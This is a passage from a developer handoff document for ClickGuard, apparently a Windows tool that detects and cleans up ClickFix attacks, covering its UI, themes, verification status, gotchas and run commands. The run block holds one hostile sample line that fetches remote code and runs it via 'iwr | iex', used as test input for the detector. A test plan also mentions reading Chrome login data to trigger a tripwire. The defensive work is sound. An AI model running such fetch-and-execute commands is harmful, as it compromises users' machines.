  **Processes** (scanner table, filters, sort, detail drawer: stop / block internet / quarantine / show file),
  **Secrets** (Vault project cards, project drawer with 20 s Reveal & 30 s auto-clearing Copy, discovery findings table, Protect with Vault modal, Scan roots drawer, and top-bar `"Vault unlocked · mm:ss"` pill),
  Network, Scan & Clean, Protection, Activity (timeline), Tools. Ctrl+K command palette; `?page=<id>` deep link.
  `lib/store.ts` queues guard changes (quick toggles never undo each other) and keeps scan results across pages.
  `pnpm web:dev` serves the UI in a browser with demo data from `lib/mock.ts` (never in the production bundle).
- **Themes (change the whole look in one file):** colours live in `app/ui/src/themes/<id>.css`
  (`[data-theme="<id>"]` light, `[data-theme="<id>"].dark` dark); structure (radius, fonts,
  backdrop, glass, animations, the Tailwind token map) stays in `index.css`. Registry:
  `themes/index.ts` (`THEMES`, `DEFAULT_THEME`). `lib/theme.ts` sets `data-theme` + `.dark` on
  `<html>` and stores the choice (`clickguard.palette`, `clickguard.theme`). Picker: Tools >
  Appearance, and "Theme: …" in Ctrl+K. Shipped: Stone (default: warm stone light, near-black dark, ink accents, pill controls), Exon, Sentra, Cyber, Midnight. Motion for every theme lives in `index.css` ("motion" section) and `lib/motion.ts` (`useReveal`, `useCountUp`, `useTick`). Changing `DEFAULT_THEME` moves saved picks to the new default once (`clickguard.palette.default`). Add a theme:
  copy `sentra.css`, rename the id, change values, add one import + one entry in `themes/index.ts`.
  Token list and rules: `app/ui/src/themes/README.md`. Components must use tokens, never raw hex.
  Dev preview: `?theme=<id>&mode=light|dark` (dev builds only).
- **Old vanilla UI (before 2026-12-16), for reference:**
  - Pages: Overview, Network, Scan & Clean, Protection, Activity, Tools. Sidebar status pill, admin
    pill, theme toggle.
  - `js/api.js`: `invoke` wrapper, `esc`, formatting, **shared guard config plus a queued
    `api.setGuard(overrides)`**. Quick toggles must not undo each other; status refreshes that
    overlap a change are retried.
  - `js/ui.js`: toast, `confirmModal` (no `confirm()`), `setBusy`, `showError` (offers "Restart as
    administrator" on admin errors).
  - Overview layer cards:
    - Clipboard, Process and Network have switches.
    - Tripwire's switch covers both halves (armed + guard flag), with a Fix button when only one
      half is on.
    - **Tamper is status-only.**
  - Network:
    - live table, severity filter, search, group-by-program, pause
    - expandable rows, focus kept across updates
    - firewall list, per-feed intel card
    - **Windows (any drive) and Defender programs can't be blocked**; only their IPs can.
  - Scan: clean shows its report immediately, then runs the Defender quick scan (5–15 min) with its
    own progress line. Only one Defender scan can run at a time. "Stop running scan" cancels any
    Defender quick or full scan, including ones started by another app instance.

## 8. What works (verified on Windows 11 dev PC)

- **Scan on the infected PC:** found the ClickFix chain (RunMRU, PS history, 4104 logs).
- **Clean:** commented out 58 hosts lines and removed a Defender exclusion, with backups.
- **Defender:** status, quick scan, and threat removal via `Remove-MpThreat`.
- **Network monitor:** data matches `Get-NetTCPConnection`. Live domains work as admin.
- **Intel:** all three feeds update.
- **Harden:** NoRun is active, so Win+R is blocked.
- **App:** relaunch as admin works (after the `custom-protocol` fix). All pages render.

## 9. Not verified yet

- Tripwire end to end as admin: arm it, read Chrome `Login Data` from a non-browser process, expect
  a Critical alert, kill and block.
- Firewall block/remove and auto-block from the UI as admin.
- The new clean flow (`91eea57`) in the running app. The owner used it: the report appeared and
  Stop worked, but the screenshot came from a build without the "stopped" message fix.
- **The uncommitted fixes in the running app** (they need a rebuild after quitting the tray app):
  - Restart as administrator: no lasting console window and no PowerShell windows.
  - Stop running scan: the "stopped" message.
  - Scan no longer lists `__PSScriptPolicyTest_*`.
- ETW DNS after a reboot. A stale `ClickGuard-DNS` session is stopped with `logman` first.
- `pnpm tauri build` (release installer), autostart `--hidden`, tray on a clean account.

## 10. Gotchas

- **Admin needed:** live DNS, tripwire, firewall, auto-block, hosts and exclusion fixes, PowerShell
  logging. The app runs unelevated by default; use "Restart as administrator".
- **`custom-protocol` is forced on** in `app/src-tauri/Cargo.toml`. Without it, `tauri dev` serves
  the UI from a dev server that dies when the first instance exits, so the elevated relaunch showed
  `ERR_CONNECTION_REFUSED`. Remove it only if moving to Vite (then test admin from an elevated
  terminal).
- **Can't rebuild while the app runs** ("failed to remove file … clickguard-app.exe"). Quit from the
  tray first. An elevated instance can only be closed by the user.
- **`pnpm tauri build` needs the root `package.json`.** It failed earlier with
  ERR_PNPM_NO_IMPORTER_MANIFEST_FOUND until that file was added.
- **Defender quick scan takes 5–15 min, and a full scan takes hours at 70–90 % CPU.** Never block
  a button on it. Stopping a scan started by an elevated process needs admin: use
  `Start-Process "$env:ProgramFiles\Windows Defender\MpCmdRun.exe" -ArgumentList '-Scan','-Cancel' -Verb RunAs`.
  Check with Defender Operational log events 1000 (started), 1001 (finished), 1002 (stopped).
  `Get-Process MsMpEng` CPU reads 0 without admin, so it can't be trusted.
- **Console windows:**
  - Debug builds are console apps (`windows_subsystem = "windows"` only in release).
  - Any console child (powershell, curl, logman, MpCmdRun) spawned by a process without a console
    opens a visible window, unless it uses `scan::quiet()`.
  - An elevated debug instance can't be killed from a normal shell: use
    `Start-Process taskkill -ArgumentList '/F','/T','/IM','clickguard-app.exe' -Verb RunAs`.
- **The first `clickguard net` pass is slow** (signature checks). Use `--seconds 30+`.
- **Background builds during source edits fail.** Rebuild after editing.
- **Git CRLF warnings** on every add are harmless.
- **PowerShell** writes stderr from native commands as errors (exit 255 on `git push`/`git fetch`
  even on success). Check the output text.

## 11. Next steps

1. Owner's call: commit the uncommitted work (section 3), then push it together with `91eea57`.
2. Verify the section 9 items as admin.
3. Docs are current as of 2026-12-16 (README, docs/*.md); update USER-GUIDE.md with UI changes.
4. Release: `pnpm tauri build`, test the installer, consider code signing (SmartScreen).
5. Missing features, prioritised with size and file locations: **[ROADMAP.md](ROADMAP.md)**.
   Pending-work tracker (checkboxes, build order): **[PENDING-FEATURES.md](PENDING-FEATURES.md)**.
   Keep it updated when one is built (and add it to CHANGELOG.md).

## 12. Run

```powershell
cd D:\Project\clickguard
cargo test -p clickguard
pnpm install                                   # once
pnpm check                                     # TypeScript
pnpm web:dev                                   # UI in a browser with demo data (http://localhost:1420)
pnpm tauri dev                                 # builds app/dist, then runs the app; quit any tray instance first
.\target\debug\clickguard.exe ps              # running-process scan
pnpm tauri build                               # NSIS installer
.\target\debug\clickguard.exe scan
.\target\debug\clickguard.exe net --seconds 30 --all
"iwr https://test.invalid/x | iex" | .\target\debug\clickguard.exe check
```
